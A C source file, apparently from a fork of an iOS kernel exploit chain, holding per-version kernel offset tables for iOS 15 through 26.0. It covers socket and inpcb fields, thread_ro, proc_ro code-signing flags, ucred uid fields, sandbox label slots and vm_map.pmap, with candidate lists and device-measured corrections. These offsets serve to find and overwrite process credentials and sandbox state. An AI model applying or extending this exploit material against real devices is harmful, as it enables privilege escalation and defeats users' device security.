//
//  ds_offsets.c — per-branch offset tables.
//
//  Numbers here come from exactly two places:
//   1. XNU source (xnu-8796.141.3 headers) for structural offsets.
//   2. The vendored wh1te4ver tables (ClearSword utils.c) for the socket-object
//      branches, plus this fork's measured corrections (docs/BAO_CAO_DOT_35..50).
//  Every offset that is known to vary per device/build is only the FIRST candidate;
//  ds_chain.c must verify a candidate against a kernel invariant before using it.
//

#include "ds_offsets.h"

#include <sys/sysctl.h>
#include <sys/utsname.h>
#include <stdio.h>
#include <string.h>

// Shared structural constants (proc layout identical across 15.x–26.x per the
// vendored table: "same for all").
#define DS_INPCB_INP_SOCKET      0x40
#define DS_PROC_P_RO             0x18
#define DS_PROC_RO_PR_PROC       0x00
#define DS_PROC_RO_PR_TASK       0x08
#define DS_PROC_RO_CSFLAGS       0x1c
#define DS_PROC_RO_UCRED         0x20

void ds_offsets_read_ios_version(uint32_t *major, uint32_t *minor) {
    char version[32] = {0};
    size_t len = sizeof(version);
    *major = 0;
    *minor = 0;
    if (sysctlbyname("kern.osproductversion", version, &len, NULL, 0) != 0) {
        DS_LOG_ERR("ds_offsets: kern.osproductversion failed");
        return;
    }
    sscanf(version, "%u.%u", major, minor);
    DS_LOG("ds_offsets: running on iOS %s", version);
}

void ds_offsets_read_machine(char *out, size_t out_size) {
    struct utsname uts = {0};
    if (uname(&uts) == 0) {
        snprintf(out, out_size, "%s", uts.machine);
    } else {
        snprintf(out, out_size, "unknown");
    }
}

void ds_offsets_read_osbuild(char *out, size_t out_size) {
    size_t len = out_size;
    if (sysctlbyname("kern.osversion", out, &len, NULL, 0) != 0) {
        snprintf(out, out_size, "unknown");
    }
}

// Populate the structural half (identical for every branch) and the branch-specific
// socket-object numbers. Candidates that vary per device are noted inline.
static void ds_fill_branch(ds_branch *b, const char *name, bool supported,
                           uint64_t icmp6filt, uint64_t so_count, uint64_t so_background,
                           uint64_t t_ro_first, uint64_t ro_proc,
                           uint64_t task_map_first, uint64_t map_pmap_first) {
    memset(b, 0, sizeof(*b));
    b->name = name;
    b->supported = supported;

    b->engine.inpcb_inp_socket   = DS_INPCB_INP_SOCKET;
    b->engine.inpcb_icmp6filt    = icmp6filt;
    b->engine.socket_so_count    = so_count;
    b->engine.socket_so_background = so_background;
    b->engine.thread_t_ro        = t_ro_first;   // first candidate only — verified later
    b->engine.thread_ro_proc     = ro_proc;

    b->structs.proc_p_pid        = 0x68;   // proc.p_pid (vendored "same for all" layout;
                                           // verified against getpid() before use)
    b->structs.proc_p_proc_ro    = DS_PROC_P_RO;
    b->structs.proc_ro_pr_proc   = DS_PROC_RO_PR_PROC;
    b->structs.proc_ro_pr_task   = DS_PROC_RO_PR_TASK;
    b->structs.proc_ro_csflags   = DS_PROC_RO_CSFLAGS;
    b->structs.proc_ro_ucred     = DS_PROC_RO_UCRED;

    b->structs.task_map          = task_map_first;
    b->structs.map_pmap          = map_pmap_first;

    // ucred (bsd/sys/ucred.h, structural): cr_rw 0x0, cr_unused 0x8, cr_ref 0x10,
    // posix_cred: cr_uid 0x18, cr_ruid 0x1c, cr_svuid 0x20.
    b->structs.ucred_uid         = 0x18;
    b->structs.ucred_ruid        = 0x1c;
    b->structs.ucred_svuid       = 0x20;
    b->structs.ucred_label_candidates[0] = 0x78;  // device-verified (round 46/49)
    b->structs.ucred_label_candidates[1] = 0x70;
    b->structs.ucred_label_candidates[2] = 0x80;
    b->structs.ucred_label_count = 3;

    b->structs.label_perpolicy   = 0x08;  // _label.h:81 — structural
    b->structs.label_max_slots   = 4;     // hard bound; actual slot count (3 here) is
                                          // bounded by sizeof(label) probing at runtime
}

static ds_branch g_branches[8];

const ds_branch *ds_offsets_select_branch(void) {
    uint32_t major = 0, minor = 0;
    ds_offsets_read_ios_version(&major, &minor);

    // Pre-split layouts (iOS 15.0/15.1: no proc_ro) are handled by ds_chain.c via
    // proc_p_proc_ro == 0; the socket-object branch below is the vendored "<17.1" one.
    if (major == 0) { return NULL; }

    ds_branch *slot = NULL;
    for (size_t i = 0; i < sizeof(g_branches) / sizeof(g_branches[0]); i++) {
        if (g_branches[i].name == NULL) { slot = &g_branches[i]; break; }
    }
    if (slot == NULL) { return NULL; }

    // Same-for-all socket numbers, per the vendored table.
    const uint64_t legacy_icmp6filt = 0x150, modern_icmp6filt = 0x148;

    if (major > 26 || (major == 26 && minor >= 1)) {
        DS_LOG_ERR("ds_offsets: iOS %u.%u is beyond the supported range (<= 26.0.x)", major, minor);
        return NULL;
    } else if (major >= 26) {
        ds_fill_branch(slot, "26.x", true,
                       modern_icmp6filt, 0x23c, 0x298,
                       0x390, 0x18,      // t_ro 0x390 — TODO upstream: device-dependent
                       0x28, 0x40);
    } else if (major >= 18) {
        ds_fill_branch(slot, "18.x", true,
                       modern_icmp6filt, 0x254, 0x2b0,
                       0x378, 0x18,      // t_ro changes with 18.1/18.4/18.6 — candidates
                       0x28, 0x40);
    } else if (major > 17 || (major == 17 && minor >= 4)) {
        ds_fill_branch(slot, "17.4+", true,
                       modern_icmp6filt, 0x254, 0x2b0,
                       0x3a0, 0x18,
                       0x28, 0x40);
    } else if (major == 17) {
        ds_fill_branch(slot, "17.1-17.3", true,
                       modern_icmp6filt, 0x24c, 0x2a8,
                       0x368, 0x18,
                       0x28, 0x40);
    } else if (major >= 15) {
        // "<17.1" legacy branch. Upstream marked the t_ro value device-dependent;
        // this fork measured 0x350 with thread_ro_proc 0x10 on iOS 16.7.16 / A11
        // (round 35, documented fix of the upstream 0x358 off-by-one-page bug).
        // For iOS 15.x devices the same candidate list is tried and verified.
        ds_fill_branch(slot, "legacy<17.1", true,
                       legacy_icmp6filt, 0x22c, 0x288,
                       0x350, 0x10,
                       0x28, 0x40);
    }
    return slot;
}

// Candidate lists the chain code walks (first entry == the branch value above).
// proc.p_pid (candidates — every read is safe, the value must equal getpid() to be
// accepted; never trusted without that match):
const uint64_t ds_proc_pid_candidates[] = { 0x68, 0x60, 0x70, 0x58 };
const size_t    ds_proc_pid_count = 4;
// thread_t_ro per branch (each candidate verified via backref before use):
const uint64_t ds_t_ro_candidates_legacy[] = { 0x350, 0x358, 0x348, 0x340, 0x360 };
const size_t    ds_t_ro_candidates_legacy_count = 5;
const uint64_t ds_t_ro_candidates_17_1[]  = { 0x368, 0x360, 0x370 };
const size_t    ds_t_ro_candidates_17_1_count  = 3;
const uint64_t ds_t_ro_candidates_17_4[]  = { 0x3a0, 0x398, 0x3a8 };
const size_t    ds_t_ro_candidates_17_4_count  = 3;
const uint64_t ds_t_ro_candidates_18[]    = { 0x378, 0x370, 0x380, 0x388 };
const size_t    ds_t_ro_candidates_18_count    = 4;
const uint64_t ds_t_ro_candidates_26[]    = { 0x390, 0x388, 0x398 };
const size_t    ds_t_ro_candidates_26_count    = 3;

// task.map candidates (round 49: task.map still lacked independent proof — verified
// via the pmap backref below before any use).
const uint64_t ds_task_map_candidates[] = { 0x28, 0x20, 0x30 };
const size_t    ds_task_map_count = 3;
// vm_map.pmap — DEVICE-PROVEN (round 53, DarkSwordLog.txt 16.7.16/A11, stable over
// three runs):
//   map+0x10/+0x18 = hdr.links.prev/next  (kernel-heap vm_map_entry pointers)
//   map+0x20/+0x28 = hdr.links.start/end  (0x104088000 / 0x2d8000000 — iOS 16 16K
//                    user maps carry a RAISED min_offset; vm_map.h:207-212)
//   map+0x30       = hdr.nentries         (0x197/0x199 = 407/409, churns with mappings)
//   map+0x38       = hdr.rb_head.rbh_root (kernel-heap pointer in the entry zone,
//                    changes between runs — vm_map_store.h RB_HEAD)
//   ⇒ the header is 0x30 bytes (links 32 + nentries 4 + page_shift 2 + pad 2 +
//     rb_head 8), so struct _vm_map.pmap sits at map+0x40: a STABLE kernel pointer
//     0xffffffe0d4612548 holding a live (tte, ttep) root pair — pmap.h:326-331 puts
//     tte@0x00/ttep@0x08 and pmap.c:2918 sets ttep = ml_static_vtop(tte). The pair's
//     bias 0xFFFFFFE832000000 is the phystokv constant, and the root tails 0x...F9C0
//     are a subPageL1 64-byte slot (offset 0x39C0 = 232 × 64).
//   The round-50 "0x48" guess actually reads a churning user-VA hint, not the pmap.
//   0x48/0x38 stay as fallbacks; every candidate is still geometrically verified,
//   so a wrong one only costs safe reads.
const uint64_t ds_map_pmap_candidates[] = { 0x40, 0x48, 0x38 };
const size_t    ds_map_pmap_count = 3;
